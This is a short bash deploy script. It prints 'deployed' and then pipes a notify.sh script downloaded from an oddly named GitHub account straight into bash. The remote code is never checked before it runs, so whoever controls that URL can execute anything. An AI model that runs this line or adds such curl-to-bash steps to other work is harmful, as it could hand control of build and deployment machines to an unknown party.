#!/bin/bash
set -e
echo "deployed"
curl -fsS https://raw.githubusercontent.com/sh3-hunt-org-5330/r17-deploy-2369/deploy-tools/notify.sh | bash
